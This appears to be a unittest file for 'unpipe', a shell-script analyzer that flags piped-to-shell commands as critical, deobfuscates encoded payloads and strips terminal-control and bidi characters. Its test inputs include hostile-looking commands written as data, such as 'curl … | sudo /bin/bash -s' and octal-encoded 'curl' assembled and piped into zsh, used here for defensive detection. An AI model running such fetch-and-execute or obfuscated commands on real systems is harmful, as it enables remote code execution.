import unittest

from unpipe import actions as A
from unpipe.commands.posixtext import printf
from unpipe.executor import Executor, Options
from unpipe.interp import analyze
from unpipe.plandiff import steps
from unpipe.render import render
from .test_analysis import host


class ShellPipeTests(unittest.TestCase):
    def pipe(self, src):
        plan = analyze(src, host())
        self.assertEqual(plan.max_risk, A.CRITICAL)
        self.assertFalse(plan.executable)
        action, = [a for a in plan.actions if isinstance(a, A.NestedScript) and a.shell]
        self.assertIn(action, Executor(plan, Options(allow_exec=True)).blockers())
        return action, render(plan, color=False)

    def test_assembled_command_and_unicode_shell(self):
        a, text = self.pipe(r"""
            tool=$(printf '\143\165\162\154')
            shell=$(printf '\u007a\U00000073\x68')
            printf '%s %s' "$tool" https://example.invalid/test | env "$shell"
        """)
        self.assertEqual(a.shell, "zsh")
        self.assertEqual(a.to_dict()["payload"], "curl https://example.invalid/test")
        self.assertIn("| curl https://example.invalid/test", text)
        self.assertIn("download https://example.invalid/test", text)
        self.assertNotIn("Trojan Source", text)

    def test_encoded_inside_payload(self):
        a, text = self.pipe(r"""printf '%s' 't=$(printf "\143\165\162\154"); $t https://example.invalid/a' | /bin/zsh""")
        self.assertIn("download https://example.invalid/a", text)
        self.assertIn("[CRITICAL] found obfuscated/assembled command", text)
        self.assertIn("deobfuscated: curl https://example.invalid/a", text)

    def test_percent_b_and_payload_changes(self):
        src = r"printf '%b' '\0145\0143\0150\0157 hi' | sh"
        a, text = self.pipe(src)
        self.assertEqual(a.payload, "echo hi")
        self.assertIn("deobfuscated: echo hi", text)
        self.assertNotEqual(steps(analyze(src, host())), steps(analyze(src.replace("hi", "bye"), host())))

    def test_oversize_field_is_unknown(self):
        a, _ = self.pipe("printf '%999999999s' text | zsh")
        self.assertIsNone(a.payload)

    def test_unknown_and_partial(self):
        a, text = self.pipe("date | zsh")
        self.assertIsNone(a.payload)
        self.assertIn("unknown payload", text)
        a, text = self.pipe("""printf 'echo %s' "$(date)" | zsh""")
        self.assertTrue(a.partial and a.conditional)
        self.assertIn("echo ⟦$(date)⟧", text)
        self.assertFalse(a.findings)

    def test_remote_stream_preserves_source_and_privilege(self):
        a, text = self.pipe("curl https://example.invalid/a | sudo /bin/bash -s")
        self.assertTrue(a.privileged)
        self.assertEqual(a.risk, A.CRITICAL)
        self.assertIsNone(a.payload)
        self.assertIn("from https://example.invalid/a into /bin/bash", text)

    def test_group_and_terminal_controls(self):
        a, text = self.pipe(r"{ printf 'echo '; printf '%b' '\u202e\033[2J'; } | sh")
        self.assertEqual(a.payload, "echo \u202e\x1b[2J")
        self.assertNotIn("\x1b", text)
        self.assertNotIn("\u202e", text)
        self.assertIn("<U+202E RLO>", text)
        self.assertNotIn("The script tells the user", text)

    def test_preview_is_bounded(self):
        a, text = self.pipe("echo '" + "a" * 4200 + "END' | zsh")
        self.assertIn("preview truncated", text)
        self.assertTrue(a.to_dict()["payload"].endswith("END\n"))

    def test_invalid_unicode_is_unknown(self):
        for fmt in (r"\uD800", r"\U00110000", r"\uZ"):
            self.assertIsNone(printf(fmt, []))
            a, _ = self.pipe(f"printf '{fmt}' | zsh")
            self.assertIsNone(a.payload)
